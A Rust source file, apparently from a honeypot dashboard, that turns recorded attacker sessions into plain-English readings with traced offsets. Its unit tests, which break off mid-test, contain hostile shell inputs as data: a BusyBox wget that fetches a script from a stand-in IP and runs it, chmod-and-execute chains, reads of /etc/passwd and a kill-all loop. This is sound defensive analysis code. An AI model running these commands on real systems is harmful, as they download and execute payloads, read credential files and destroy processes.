//! Readings: what a recorded line means, in one plain sentence (#5133).
//!
//! The dashboard shows a recorded line and, beside it, a sentence that says
//! what the line means. That sentence is made here, never in the dashboard,
//! and never by a language model.
//!
//! # The contract
//!
//! - A reading is produced by a **fixed rule** over recorded fields. Each
//!   clause names its rule and the fields it rests on, so that every sentence
//!   on screen can be traced back to what was recorded.
//! - **No rule matches, no reading.** The line then simply stands there.
//!   Nothing is inferred from free text that no rule names.
//! - A reading is an **addition**. It never replaces `detail`, never shortens
//!   it and never changes it; `start`/`end` only point into it.
//! - `start` and `end` are offsets into the row's `detail`, counted in UTF-16
//!   code units, because that is how the browser indexes a string. A clause
//!   without them is about the whole line.
//! - The offsets quote the **decisive part** of a command: the address a file
//!   is fetched from, the file that is started, the word that is decoded. A
//!   clause that is about a command as a whole (`uname -a`, a search through
//!   several directories) says so with `whole_command`; its offsets then span
//!   that command, to say which one, and nothing in it is singled out.
//! - A sentence says what the visitor did. It does not say how the system
//!   answered beyond what the event itself records.

use serde::Serialize;
use serde_json::Value;

/// What one recorded line means. Present only when at least one rule matched.
#[derive(Debug, Clone, PartialEq, Serialize, utoipa::ToSchema)]
pub struct Reading {
    /// One clause per rule that matched, in the order of the line.
    pub clauses: Vec<Clause>,
}

/// One sentence, the rule that made it and the part of the line it is about.
#[derive(Debug, Clone, PartialEq, Serialize, utoipa::ToSchema)]
pub struct Clause {
    /// The sentence, in plain English.
    pub text: String,
    /// The rule that produced it, e.g. `shell.fetch`.
    pub rule: &'static str,
    /// The recorded fields the rule read, e.g. `honeypot.input`.
    pub fields: Vec<&'static str>,
    /// Where the part it is about starts in `detail` (UTF-16 code units).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub start: Option<u32>,
    /// Where that part ends in `detail` (UTF-16 code units, exclusive).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub end: Option<u32>,
    /// The offsets span a whole command, none of whose parts is the decisive
    /// one. Absent when the offsets quote a decisive part.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub whole_command: bool,
}

fn s(v: &Value) -> &str {
    v.as_str().unwrap_or("")
}

fn whole(text: impl Into<String>, rule: &'static str, fields: &[&'static str]) -> Clause {
    Clause {
        text: text.into(),
        rule,
        fields: fields.to_vec(),
        start: None,
        end: None,
        whole_command: false,
    }
}

/// A clause about `detail[from..to]` (byte offsets), as UTF-16 offsets.
fn part(
    detail: &str,
    from: usize,
    to: usize,
    text: impl Into<String>,
    rule: &'static str,
    fields: &[&'static str],
) -> Clause {
    let units = |upto: usize| detail[..upto].encode_utf16().count() as u32;
    Clause {
        text: text.into(),
        rule,
        fields: fields.to_vec(),
        start: Some(units(from)),
        end: Some(units(to)),
        whole_command: false,
    }
}

/// A clause about the first place `needle` stands in `detail`, or about the
/// whole line when it does not stand there.
fn about(
    detail: &str,
    needle: &str,
    text: impl Into<String>,
    rule: &'static str,
    fields: &[&'static str],
) -> Clause {
    match (!needle.is_empty()).then(|| detail.find(needle)).flatten() {
        Some(at) => part(detail, at, at + needle.len(), text, rule, fields),
        None => whole(text, rule, fields),
    }
}

/// The reading of one event. `hp` is the event's `honeypot` object as the
/// detail line saw it (scrubbed where the secrets boundary applies), and
/// `detail` is that line.
pub fn for_event(sensor: &str, hp: &Value, detail: &str) -> Option<Reading> {
    let clauses = match sensor {
        "cowrie" => cowrie(hp, detail),
        "multipot" => multipot(hp, detail),
        "dionaea" => dionaea(hp),
        "endlessh" | "rdp-honeypot" => match s(&hp["event"]) {
            "connect" => vec![whole(
                "Opened a connection.",
                "net.connect",
                &["honeypot.event"],
            )],
            "disconnect" => vec![whole(
                "The connection ended.",
                "net.close",
                &["honeypot.event"],
            )],
            _ => Vec::new(),
        },
        _ => Vec::new(),
    };
    (!clauses.is_empty()).then_some(Reading { clauses })
}

fn duration(ms: u64) -> String {
    match ms {
        0..=999 => format!("{ms} ms"),
        1_000..=59_999 => format!("{:.1} s", ms as f64 / 1000.0),
        _ => format!("{} min {} s", ms / 60_000, (ms % 60_000) / 1000),
    }
}

fn cowrie(hp: &Value, detail: &str) -> Vec<Clause> {
    const EID: &str = "honeypot.eventid";
    let user = s(&hp["username"]);
    let pair = format!("{user} / {}", s(&hp["password"]));
    match s(&hp["eventid"]) {
        "cowrie.session.connect" => vec![whole("Opened a connection.", "net.connect", &[EID])],
        "cowrie.session.closed" => vec![match hp["duration_ms"].as_u64() {
            Some(ms) => whole(
                format!("The connection ended after {}.", duration(ms)),
                "net.close",
                &[EID, "honeypot.duration_ms"],
            ),
            None => whole("The connection ended.", "net.close", &[EID]),
        }],
        "cowrie.login.failed" => vec![about(
            detail,
            &pair,
            "Tried this user name and password. The sign-in was refused.",
            "login.refused",
            &[EID, "honeypot.username", "honeypot.password"],
        )],
        "cowrie.login.success" => vec![about(
            detail,
            &pair,
            "Signed in with this user name and password.",
            "login.accepted",
            &[EID, "honeypot.username", "honeypot.password"],
        )],
        "cowrie.command.input" | "cowrie.command.failed" | "cowrie.command.success" => {
            let input = s(&hp["input"]);
            // The detail line ends with the input; without that the offsets
            // would point at something else, so there is no reading.
            match detail
                .len()
                .checked_sub(input.len())
                .filter(|at| detail.ends_with(input) && detail.is_char_boundary(*at))
            {
                Some(at) if !input.is_empty() => shell(detail, at, input),
                _ => Vec::new(),
            }
        }
        "cowrie.telnet.option" => telnet_option(hp).into_iter().collect(),
        "cowrie.client.version" => vec![about(
            detail,
            s(&hp["version"]),
            "Named its SSH client software.",
            "ssh.client-version",
            &[EID, "honeypot.version"],
        )],
        "cowrie.client.kex" => vec![about(
            detail,
            s(&hp["hassh"]),
            "Sent its key-exchange offer. HASSH is the fingerprint of that offer.",
            "ssh.kex",
            &[EID, "honeypot.hassh"],
        )],
        "cowrie.client.size" => vec![whole(
            "Reported the size of its terminal window.",
            "ssh.terminal-size",
            &[EID],
        )],
        "cowrie.log.closed" => vec![whole(
            "The terminal recording of this session was saved.",
            "session.recording",
            &[EID],
        )],
        "cowrie.session.file_download" => {
            vec![whole(
                "Fetched a file. It was kept as a payload.",
                "file.fetched",
                &[EID, "honeypot.shasum"],
            )]
        }
        "cowrie.session.file_upload" => {
            vec![whole(
                "Uploaded a file. It was kept as a payload.",
                "file.uploaded",
                &[EID, "honeypot.shasum"],
            )]
        }
        "cowrie.session.file_download.failed" => vec![about(
            detail,
            s(&hp["url"]),
            "Tried to fetch a file from this address. The download failed.",
            "file.fetch-failed",
            &[EID, "honeypot.url"],
        )],
        "cowrie.direct-tcpip.request" => vec![whole(
            "Asked to open a connection to another host through this one.",
            "ssh.forward-request",
            &[EID, "honeypot.dst_ip", "honeypot.dst_port"],
        )],
        _ => Vec::new(),
    }
}

/// Telnet option negotiation (RFC 854/855): who proposed what.
fn telnet_option(hp: &Value) -> Option<Clause> {
    let verb = match s(&hp["command"]) {
        "WILL" => "Offered to use",
        "WONT" => "Declined to use",
        "DO" => "Asked the server to use",
        "DONT" => "Asked the server not to use",
        _ => return None,
    };
    let name = s(&hp["option_name"]);
    if name.is_empty() {
        return None;
    }
    let gloss = match name {
        "NAWS" => " (window size)",
        "ECHO" => " (echoing typed characters)",
        "SGA" => " (suppress go-ahead)",
        "TTYPE" => " (terminal type)",
        "LINEMODE" => " (line-by-line input)",
        "NEW-ENVIRON" | "NEW_ENVIRON" => " (environment variables)",
        "TSPEED" => " (terminal speed)",
        "LFLOW" => " (flow control)",
        "XDISPLOC" => " (X display location)",
        "BINARY" => " (8-bit data)",
        _ => "",
    };
    Some(whole(
        format!("{verb} the Telnet option {name}{gloss}."),
        "telnet.option",
        &[
            "honeypot.eventid",
            "honeypot.command",
            "honeypot.option_name",
        ],
    ))
}

fn multipot(hp: &Value, detail: &str) -> Vec<Clause> {
    const EV: &str = "honeypot.event";
    match s(&hp["event"]) {
        "connect" => vec![whole("Opened a connection.", "net.connect", &[EV])],
        "login" => {
            let pair = format!("{} / {}", s(&hp["username"]), s(&hp["password"]));
            vec![about(
                detail,
                &pair,
                "Tried this user name and password.",
                "login.attempt",
                &[EV, "honeypot.username", "honeypot.password"],
            )]
        }
        "command" if s(&hp["proto"]) == "redis" => {
            let command = s(&hp["command"]);
            redis(command)
                .map(|text| {
                    about(
                        detail,
                        command,
                        text,
                        "redis.command",
                        &[EV, "honeypot.proto", "honeypot.command"],
                    )
                })
                .into_iter()
                .collect()
        }
        _ => Vec::new(),
    }
}

/// Redis commands by their first word, as the Redis command reference
/// describes them.
fn redis(command: &str) -> Option<String> {
    let mut words = command.split_whitespace();
    let first = words.next()?.to_ascii_uppercase();
    let second = words.next().unwrap_or("").to_ascii_uppercase();
    Some(match (first.as_str(), second.as_str()) {
        ("INFO", _) => "Asks the Redis server for its version and state.".into(),
        ("FLUSHALL", _) => "Deletes every key in every database of the Redis server.".into(),
        ("FLUSHDB", _) => "Deletes every key in the current Redis database.".into(),
        ("SAVE", _) | ("BGSAVE", _) => "Tells Redis to write its data to a file on disk.".into(),
        ("CONFIG", "SET") => "Changes a setting of the running Redis server.".into(),
        ("CONFIG", "GET") => "Reads a setting of the running Redis server.".into(),
        ("SLAVEOF", _) | ("REPLICAOF", _) => {
            "Makes this Redis server copy its data from another server.".into()
        }
        ("MODULE", "LOAD") => "Loads a code module into the Redis server.".into(),
        ("EVAL", _) => "Runs a Lua script inside the Redis server.".into(),
        ("SET", _) => "Stores a value under a key.".into(),
        ("GET", _) | ("GETRANGE", _) => "Reads a value by its key.".into(),
        ("KEYS", _) | ("SCAN", _) => "Lists the keys the Redis server holds.".into(),
        ("AUTH", _) => "Sends a password to the Redis server.".into(),
        ("PING", _) => "Checks that the Redis server answers.".into(),
        _ => return None,
    })
}

fn dionaea(hp: &Value) -> Vec<Clause> {
    const ORIGIN: &str = "honeypot.origin";
    const PROTOCOL: &str = "honeypot.data.connection.protocol";
    let data = &hp["data"];
    let service = match s(&data["connection"]["protocol"]) {
        "smbd" => "the file-sharing service (SMB)",
        "SipSession" | "SipCall" => "the telephone service (SIP)",
        "ftpd" => "the FTP service",
        "mysqld" => "the MySQL service",
        "mssqld" => "the SQL Server service",
        "pptpd" => "the VPN service (PPTP)",
        "epmapper" => "the Windows RPC endpoint mapper",
        "printerd" => "the printer service",
        "mongod" => "the MongoDB service",
        "Memcache" => "the Memcached service",
        "upnpd" => "the UPnP service",
        "TftpServerHandler" => "the TFTP service",
        "mqttd" => "the MQTT service",
        "httpd" => "the web service",
        _ => "",
    };
    match s(&hp["origin"]) {
        "dionaea.connection.tcp.accept" if !service.is_empty() => {
            vec![whole(
                format!("Opened a TCP connection to {service}."),
                "net.connect",
                &[ORIGIN, PROTOCOL],
            )]
        }
        "dionaea.connection.udp.connect" if !service.is_empty() => {
            vec![whole(
                format!("Sent a UDP packet to {service}."),
                "net.connect",
                &[ORIGIN, PROTOCOL],
            )]
        }
        "dionaea.connection.free" => vec![whole("The connection ended.", "net.close", &[ORIGIN])],
        "dionaea.modules.python.sip.command" => {
            let text = match s(&data["method"]) {
                "REGISTER" => "Tried to register a phone account.",
                "INVITE" => "Tried to place a call.",
                "OPTIONS" => "Asked which SIP requests the server supports.",
                "ACK" => "Confirmed the answer to a call request.",
                "BYE" => "Ended a call.",
                "CANCEL" => "Cancelled a call request.",
                _ => return Vec::new(),
            };
            vec![whole(text, "sip.method", &[ORIGIN, "honeypot.data.method"])]
        }
        "dionaea.modules.python.mysql.login" | "dionaea.modules.python.mssql.login" => {
            vec![whole(
                "Tried to sign in to the database.",
                "login.attempt",
                &[ORIGIN],
            )]
        }
        "dionaea.download.complete" => vec![whole(
            "Delivered a file. It was kept as a payload.",
            "file.fetched",
            &[ORIGIN],
        )],
        _ => Vec::new(),
    }
}

// ---------------------------------------------------------------------------
// Shell command lines
// ---------------------------------------------------------------------------

const INPUT: &[&str] = &["honeypot.input"];

/// The commands of a shell line: byte ranges of `line` between `;`, `&&`,
/// `||`, `|`, `&` and line breaks that stand outside quotes, trimmed.
fn segments(line: &str) -> Vec<(usize, usize)> {
    let bytes = line.as_bytes();
    let mut out = Vec::new();
    let (mut from, mut at) = (0, 0);
    let mut quote = 0u8;
    let mut push = |from: usize, to: usize| {
        let piece = &line[from..to];
        let lead = piece.len() - piece.trim_start().len();
        let kept = piece.trim().len();
        if kept > 0 {
            out.push((from + lead, from + lead + kept));
        }
    };
    while at < bytes.len() {
        let byte = bytes[at];
        match (quote, byte) {
            (0, b'\\') => at += 1,
            (0, b'\'' | b'"') => quote = byte,
            (q, b) if q != 0 && q == b => quote = 0,
            (b'"', b'\\') => at += 1,
            (0, b';' | b'\n' | b'|' | b'&') => {
                // `>&` and `&>` are redirects, not separators.
                let redirect = byte == b'&'
                    && (at > 0 && bytes[at - 1] == b'>' || bytes.get(at + 1) == Some(&b'>'));
                if redirect {
                    at += 1;
                    continue;
                }
                push(from, at);
                // `&&` and `||` are one separator.
                if bytes.get(at + 1) == Some(&byte) && byte != b';' && byte != b'\n' {
                    at += 1;
                }
                from = at + 1;
            }
            _ => {}
        }
        at += 1;
    }
    push(from, line.len().max(from));
    out
}

/// One word of a command: its text with the quotes taken off, and where it
/// stands in the command (byte range, quotes included).
struct Word {
    text: String,
    from: usize,
    to: usize,
}

/// The words of one command. Only what a rule needs: no variable expansion,
/// no globbing.
fn words(command: &str) -> Vec<Word> {
    let mut out = Vec::new();
    let mut text = String::new();
    // Where the word that is being read starts, and where it ends so far.
    let mut span: Option<(usize, usize)> = None;
    let mut quote = None;
    let mut chars = command.char_indices();
    while let Some((at, c)) = chars.next() {
        let after = at + c.len_utf8();
        let from = span.map_or(at, |(from, _)| from);
        match (quote, c) {
            (None, '\\') => {
                if let Some((next_at, next)) = chars.next() {
                    text.push(next);
                    span = Some((from, next_at + next.len_utf8()));
                }
            }
            (None, '\'' | '"') => {
                quote = Some(c);
                span = Some((from, after));
            }
            (Some(q), c) if q == c => {
                quote = None;
                span = Some((from, after));
            }
            (None, c) if c.is_whitespace() => {
                if let Some((from, to)) = span.take() {
                    out.push(Word {
                        text: std::mem::take(&mut text),
                        from,
                        to,
                    });
                }
            }
            (_, c) => {
                text.push(c);
                span = Some((from, after));
            }
        }
    }
    if let Some((from, to)) = span {
        out.push(Word { text, from, to });
    }
    out
}

/// Where a word stands without the quotes around it, when it is one quoted
/// run: the part to point at is the value, not its quotes.
fn inside_quotes(command: &str, (from, to): (usize, usize)) -> (usize, usize) {
    let raw = &command[from..to];
    let quoted = raw.len() >= 2
        && [('\'', '\''), ('"', '"')]
            .iter()
            .any(|(open, close)| raw.starts_with(*open) && raw.ends_with(*close))
        && raw[1..raw.len() - 1].chars().all(|c| c != '\'' && c != '"');
    if quoted {
        (from + 1, to - 1)
    } else {
        (from, to)
    }
}

/// The host of `scheme://host[:port]/...`, when the word is such an address.
fn url_host(word: &str) -> Option<&str> {
    let rest = ["http://", "https://", "ftp://", "tftp://"]
        .iter()
        .find_map(|scheme| word.strip_prefix(scheme))?;
    let authority = rest.split(['/', '?', '#']).next()?;
    let host = authority.rsplit('@').next()?;
    let host = if host.starts_with('[') {
        host.split(']').next().map(|h| &h[1..])?
    } else {
        host.split(':').next()?
    };
    (!host.is_empty()
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':')))
    .then_some(host)
}

/// The bytes of `\xNN` escapes only, as printable ASCII; `None` when the word
/// holds anything else.
fn hex_marker(word: &str) -> Option<String> {
    let mut out = String::new();
    let mut rest = word;
    while !rest.is_empty() {
        let hex = rest.strip_prefix("\\x")?.get(..2)?;
        let byte = u8::from_str_radix(hex, 16).ok()?;
        if !(0x20..0x7f).contains(&byte) {
            return None;
        }
        out.push(byte as char);
        rest = &rest[4..];
    }
    (!out.is_empty()).then_some(out)
}

/// A file a rule may name in its sentence: short and made of ordinary path
/// characters. Anything else is spoken of as "a file", the line shows it.
fn plain_path(word: &str) -> Option<&str> {
    (word.len() <= 80
        && !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | '+' | '~')))
    .then_some(word)
}

fn named(word: &str) -> String {
    plain_path(word)
        .map(String::from)
        .unwrap_or_else(|| "a file".into())
}

/// What `cat <path>` reads, for the paths that say something about the system.
fn known_file(path: &str) -> Option<&'static str> {
    Some(match path {
        "/proc/cpuinfo" => "Reads the description of the processor.",
        "/proc/meminfo" => "Reads how much memory the system has.",
        "/proc/mounts" => "Reads the list of mounted file systems.",
        "/proc/version" => "Reads the kernel version.",
        "/proc/loadavg" => "Reads the system load.",
        "/proc/1/cgroup" | "/proc/self/cgroup" => {
            "Reads the control groups of a process, which show whether it runs in a container."
        }
        "/proc/1/cmdline" => "Reads the command line of the first process.",
        "/proc/self/status" => "Reads the state of its own process.",
        "/etc/passwd" => "Reads the list of user accounts.",
        "/etc/shadow" => "Reads the stored password hashes.",
        "/etc/group" => "Reads the list of user groups.",
        "/etc/issue"
        | "/etc/os-release"
        | "/etc/debian_version"
        | "/etc/redhat-release"
        | "/etc/lsb-release" => "Reads which system release this is.",
        "/etc/hostname" => "Reads the host name.",
        "/etc/hosts" => "Reads the local list of host names.",
        "/etc/resolv.conf" => "Reads which name servers the system uses.",
        "/etc/apt/sources.list" => "Reads where the system gets its packages from.",
        "/etc/crontab" => "Reads the system's scheduled jobs.",
        _ => return None,
    })
}

/// The decisive part of a command, as a byte range in it. `None`: the
/// sentence is about the command as a whole.
type Decisive = Option<(usize, usize)>;

/// The reading of one command, or none: the sentence, its rule and the part
/// of the command the sentence turns on.
fn command(text: &str) -> Option<(String, &'static str, Decisive)> {
    // A redirect that only creates a file: `>/tmp/.x`, `> /tmp/0`.
    if let Some(target) = text.strip_prefix('>').map(str::trim) {
        let path = plain_path(target)?;
        let from = text.len() - text[1..].trim_start().len();
        return Some((format!("Creates the empty file {path}, which shows whether the directory can be written to."), "shell.write-test", Some((from, from + target.len()))));
    }
    let found = words(text);
    let mut places: Vec<(usize, usize)> = found
        .iter()
        .map(|word| inside_quotes(text, (word.from, word.to)))
        .collect();
    let mut argv: Vec<String> = found.into_iter().map(|word| word.text).collect();
    // BusyBox runs its tools as `busybox <tool> ...`.
    let via_busybox = matches!(
        argv.first().map(String::as_str),
        Some("/bin/busybox" | "busybox")
    );
    if via_busybox {
        match argv.get(1).map(String::as_str) {
            None => {
                return Some((
                    "Calls BusyBox without a tool, which lists the tools it has.".into(),
                    "shell.busybox-list",
                    None,
                ))
            }
            Some(tool) if tool.len() >= 3 && tool.chars().all(|c| c.is_ascii_uppercase()) => {
                return Some((
                    "Calls BusyBox with a tool name that is not a tool. The answer shows what kind of system this is.".into(),
                    "shell.busybox-probe",
                    Some(places[1]),
                ));
            }
            Some(_)
                if argv.len() == 2
                    && matches!(argv[1].as_str(), "wget" | "tftp" | "ftpget" | "curl" | "nc") =>
            {
                return Some((
                    format!(
                        "Calls {} without arguments, which shows whether the tool exists.",
                        argv[1]
                    ),
                    "shell.tool-check",
                    Some(places[1]),
                ));
            }
            Some(_) => {
                argv.remove(0);
                places.remove(0);
            }
        }
    }
    let name = argv.first()?.rsplit('/').next().unwrap_or("").to_string();
    let args: Vec<&str> = argv[1..].iter().map(String::as_str).collect();
    let plain: Vec<&str> = args
        .iter()
        .copied()
        .filter(|a| !a.starts_with('-'))
        .collect();
    let local = argv[0].starts_with("./");
    // Where a word of the command stands, to point at it.
    let place = |word: &str| {
        argv.iter()
            .position(|candidate| candidate == word)
            .map(|index| places[index])
    };
    let (sentence, rule, decisive): (String, &'static str, Decisive) = match name.as_str() {
        _ if local => (
            format!("Starts {}.", named(&argv[0])),
            "shell.run",
            Some(places[0]),
        ),
        "enable" if args.is_empty() => (
            "Asks a network device for privileged mode.".into(),
            "console.enable",
            None,
        ),
        "config" if args == ["terminal"] => (
            "Asks a network device for configuration mode.".into(),
            "console.configure",
            None,
        ),
        "system" | "shell" | "linuxshell" | "start" if args.is_empty() => (
            "A console word that opens a system shell on some routers and cameras.".into(),
            "console.shell-word",
            None,
        ),
        "sh" | "bash" | "ash" if args.is_empty() => ("Starts a shell.".into(), "shell.shell", None),
        "su" if args.is_empty() => (
            "Asks to become the administrator (root).".into(),
            "shell.su",
            None,
        ),
        "exit" | "logout" | "quit" => ("Ends the session.".into(), "shell.exit", None),
        "echo" => {
            let escapes = args.iter().any(|a| a.starts_with('-') && a.contains('e'));
            let marker = plain
                .first()
                .and_then(|word| hex_marker(word))
                .filter(|_| escapes && plain.len() == 1)?;
            (
                format!("Prints the bytes written as hex: \u{201c}{marker}\u{201d}."),
                "shell.echo-hex",
                place(plain[0]),
            )
        }
        "wget" | "curl" => {
            let (address, host) = plain
                .iter()
                .find_map(|word| url_host(word).map(|host| (*word, host)))?;
            (
                format!("Fetches a file from {host}."),
                "shell.fetch",
                place(address),
            )
        }
        "tftp" => {
            let host = args
                .iter()
                .position(|a| *a == "-g")
                .and_then(|_| plain.first())
                .and_then(|h| plain_path(h))?;
            (
                format!("Fetches a file from {host} over TFTP."),
                "shell.fetch",
                place(host),
            )
        }
        "ftpget" => {
            let host = plain.first().and_then(|h| plain_path(h))?;
            (
                format!("Fetches a file from {host} over FTP."),
                "shell.fetch",
                place(host),
            )
        }
        "chmod" => {
            let mode = *plain.first()?;
            let executable = mode.contains('x')
                || (mode.len() >= 3
                    && mode.chars().all(|c| c.is_ascii_digit())
                    && mode.bytes().any(|d| (d - b'0') & 1 == 1));
            if !executable || plain.len() < 2 {
                return None;
            }
            (
                format!("Makes {} executable.", named(plain[1])),
                "shell.make-executable",
                place(plain[1]),
            )
        }
        "rm" => {
            if plain.is_empty() {
                return None;
            }
            (
                if plain.len() == 1 {
                    format!("Deletes {}.", named(plain[0]))
                } else {
                    format!("Deletes {} files or directories.", plain.len())
                },
                "shell.delete",
                (plain.len() == 1).then(|| place(plain[0])).flatten(),
            )
        }
        "cd" if plain.len() == 1 => (
            format!("Changes to the directory {}.", plain_path(plain[0])?),
            "shell.cd",
            place(plain[0]),
        ),
        "cat" => match plain.as_slice() {
            [] => return None,
            [one] => match known_file(one) {
                Some(text) => (text.into(), "shell.read-system-file", place(one)),
                None => (
                    format!("Reads the file {}.", plain_path(one)?),
                    "shell.read-file",
                    place(one),
                ),
            },
            many => (
                format!("Reads {} files.", many.len()),
                "shell.read-file",
                None,
            ),
        },
        "uname" => (
            "Asks for the system name and kernel version.".into(),
            "shell.system-info",
            None,
        ),
        "id" | "whoami" if plain.is_empty() => ("Asks which user it is.".into(), "shell.who-am-i", None),
        "hostname" => ("Asks for the host name.".into(), "shell.system-info", None),
        "uptime" => (
            "Asks how long the system has been running.".into(),
            "shell.system-info",
            None,
        ),
        "nproc" => (
            "Asks how many processors the system has.".into(),
            "shell.system-info",
            None,
        ),
        "free" => (
            "Asks how much memory is in use.".into(),
            "shell.system-info",
            None,
        ),
        "lscpu" => (
            "Asks for the description of the processor.".into(),
            "shell.system-info",
            None,
        ),
        "df" => ("Asks how full the disks are.".into(), "shell.system-info", None),
        "env" | "printenv" if plain.is_empty() => (
            "Lists the environment variables.".into(),
            "shell.system-info",
            None,
        ),
        "mount" if plain.is_empty() => (
            "Lists the mounted file systems.".into(),
            "shell.system-info",
            None,
        ),
        "history" => ("Lists the commands typed earlier.".into(), "shell.history", None),
        "ps" => ("Lists the running processes.".into(), "shell.processes", None),
        "w" | "who" if plain.is_empty() => ("Asks who is signed in.".into(), "shell.who", None),
        "ls" => ("Lists files.".into(), "shell.list", None),
        "dpkg" if args.first() == Some(&"-l") => {
            ("Lists the installed packages.".into(), "shell.packages", None)
        }
        "crontab" if args.first() == Some(&"-l") => (
            "Lists the scheduled jobs of this user.".into(),
            "shell.scheduled",
            None,
        ),
        "passwd" => ("Changes a password.".into(), "shell.password", None),
        _ => return None,
    };
    Some((sentence, rule, decisive))
}

/// Clauses for a shell line that stands at `detail[at..]`.
fn shell(detail: &str, at: usize, line: &str) -> Vec<Clause> {
    let read: Vec<(usize, usize, String, &'static str, Decisive)> = segments(line)
        .into_iter()
        .filter_map(|(from, to)| {
            command(&line[from..to]).map(|(text, rule, decisive)| (from, to, text, rule, decisive))
        })
        .collect();
    // A clause about a command as a whole: its offsets say which command.
    let whole_command = |from: usize, to: usize, text: String, rule: &'static str| Clause {
        whole_command: true,
        ..part(detail, at + from, at + to, text, rule, INPUT)
    };
    let mut out: Vec<Clause> = Vec::new();
    let mut index = 0;
    while index < read.len() {
        let (from, to, text, rule, decisive) = &read[index];
        // A run of "create a file here, then go there" is one search for a
        // writable directory, however many directories it tries.
        let mut end = index;
        let mut tests = 0;
        while end < read.len() && matches!(read[end].3, "shell.write-test" | "shell.cd") {
            tests += usize::from(read[end].3 == "shell.write-test");
            end += 1;
        }
        if tests >= 2 {
            out.push(whole_command(
                *from,
                read[end - 1].1,
                format!("Tries {tests} directories and creates an empty file in each, which shows where it can write."),
                "shell.write-test",
            ));
            index = end;
            continue;
        }
        out.push(match decisive {
            Some((part_from, part_to)) => part(
                detail,
                at + from + part_from,
                at + from + part_to,
                text.clone(),
                rule,
                INPUT,
            ),
            None => whole_command(*from, *to, text.clone(), rule),
        });
        index += 1;
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    /// The text a clause points at.
    fn marked(detail: &str, clause: &Clause) -> String {
        let units: Vec<u16> = detail.encode_utf16().collect();
        String::from_utf16(&units[clause.start.unwrap() as usize..clause.end.unwrap() as usize])
            .unwrap()
    }

    fn command_reading(input: &str) -> (String, Vec<Clause>) {
        let detail = format!("cmd: {input}");
        let hp = json!({"eventid": "cowrie.command.input", "input": input});
        let clauses = for_event("cowrie", &hp, &detail)
            .map(|r| r.clauses)
            .unwrap_or_default();
        (detail, clauses)
    }

    #[test]
    fn no_rule_means_no_reading() {
        for input in [
            "frobnicate --now",
            "for pid in /proc/[0-9]*; do kill -9 $pid; done",
            "echo hello",
            "cat",
            "chmod 644 notes",
        ] {
            let (_, clauses) = command_reading(input);
            assert!(
                clauses.is_empty(),
                "{input:?} must stand without a reading, got {clauses:?}"
            );
        }
        assert_eq!(
            for_event("cowrie", &json!({"eventid": "cowrie.session.params"}), ""),
            None
        );
        assert_eq!(
            for_event(
                "a-sensor-without-rules",
                &json!({"event": "connect"}),
                "connect"
            ),
            None
        );
    }

    #[test]
    fn every_clause_names_its_rule_and_fields() {
        let (_, clauses) = command_reading("uname -a; cat /proc/cpuinfo | head -5");
        assert_eq!(clauses.len(), 2);
        for clause in &clauses {
            assert!(!clause.rule.is_empty());
            assert_eq!(clause.fields, vec!["honeypot.input"]);
        }
    }

    #[test]
    fn a_clause_points_at_the_decisive_part_of_its_own_command() {
        let (detail, clauses) = command_reading("cd /tmp; chmod +x .k; ./.k");
        let texts: Vec<_> = clauses
            .iter()
            .map(|c| (marked(&detail, c), c.text.as_str(), c.rule))
            .collect();
        assert_eq!(
            texts,
            vec![
                (
                    "/tmp".to_string(),
                    "Changes to the directory /tmp.",
                    "shell.cd"
                ),
                (
                    ".k".to_string(),
                    "Makes .k executable.",
                    "shell.make-executable"
                ),
                ("./.k".to_string(), "Starts ./.k.", "shell.run"),
            ]
        );
        assert!(clauses.iter().all(|c| !c.whole_command));
        // The same file twice in a chain: each clause points into its own command.
        let (detail, clauses) = command_reading("chmod 777 i; rm i");
        assert_eq!(
            (clauses[0].start, clauses[1].start),
            (
                Some(detail.find("i;").unwrap() as u32),
                Some(detail.len() as u32 - 1)
            )
        );
    }

    #[test]
    fn a_command_without_a_decisive_part_is_quoted_as_a_whole() {
        // Nothing in `uname -a` is the point more than the rest: the clause
        // says which command it is about and singles nothing out.
        let (detail, clauses) = command_reading("cd /tmp; uname -a; rm a b");
        assert_eq!(
            clauses
                .iter()
                .map(|c| (marked(&detail, c), c.whole_command))
                .collect::<Vec<_>>(),
            vec![
                ("/tmp".to_string(), false),
                ("uname -a".to_string(), true),
                ("rm a b".to_string(), true),
            ]
        );
        assert_eq!(
            serde_json::to_value(&clauses[1]).unwrap()["whole_command"],
            json!(true)
        );
        // A decisive part is the default and is not spelled out.
        assert!(serde_json::to_value(&clauses[0])
            .unwrap()
            .get("whole_command")
            .is_none());
    }

    #[test]
    fn words_know_where_they_stand() {
        let command = "chmod +x 'a b' \"c\"d e\\ f";
        let found: Vec<_> = words(command)
            .into_iter()
            .map(|w| (w.text, &command[w.from..w.to]))
            .collect();
        assert_eq!(
            found,
            vec![
                ("chmod".to_string(), "chmod"),
                ("+x".to_string(), "+x"),
                ("a b".to_string(), "'a b'"),
                ("cd".to_string(), "\"c\"d"),
                ("e f".to_string(), "e\\ f"),
            ]
        );
        // One quoted run is pointed at without its quotes; a word that is
        // only partly quoted keeps them.
        assert_eq!(inside_quotes(command, (9, 14)), (10, 13));
        assert_eq!(inside_quotes(command, (15, 19)), (15, 19));
    }

    #[test]
    fn offsets_count_utf16_units() {
        // "é" is one UTF-16 unit and two bytes, the emoji two units and four bytes.
        let (detail, clauses) = command_reading("echo é😀; cat /etc/passwd");
        assert_eq!(clauses.len(), 1);
        assert_eq!(marked(&detail, &clauses[0]), "/etc/passwd");
    }

    #[test]
    fn separators_inside_quotes_do_not_split() {
        assert_eq!(segments("echo 'a;b' ; id"), vec![(0, 10), (13, 15)]);
        assert_eq!(
            segments("a && b || c | d\ne"),
            vec![(0, 1), (5, 6), (10, 11), (14, 15), (16, 17)]
        );
        assert_eq!(segments("ls 2>&1; id"), vec![(0, 7), (9, 11)]);
    }

    #[test]
    fn fetches_name_the_host_and_nothing_else() {
        let (detail, clauses) =
            command_reading("/bin/busybox wget http://198.51.100.7/x.sh -O -> x;chmod 777 x;./x");
        assert_eq!(clauses[0].text, "Fetches a file from 198.51.100.7.");
        // The address is the point of a fetch, not the tool or its switches.
        assert_eq!(marked(&detail, &clauses[0]), "http://198.51.100.7/x.sh");
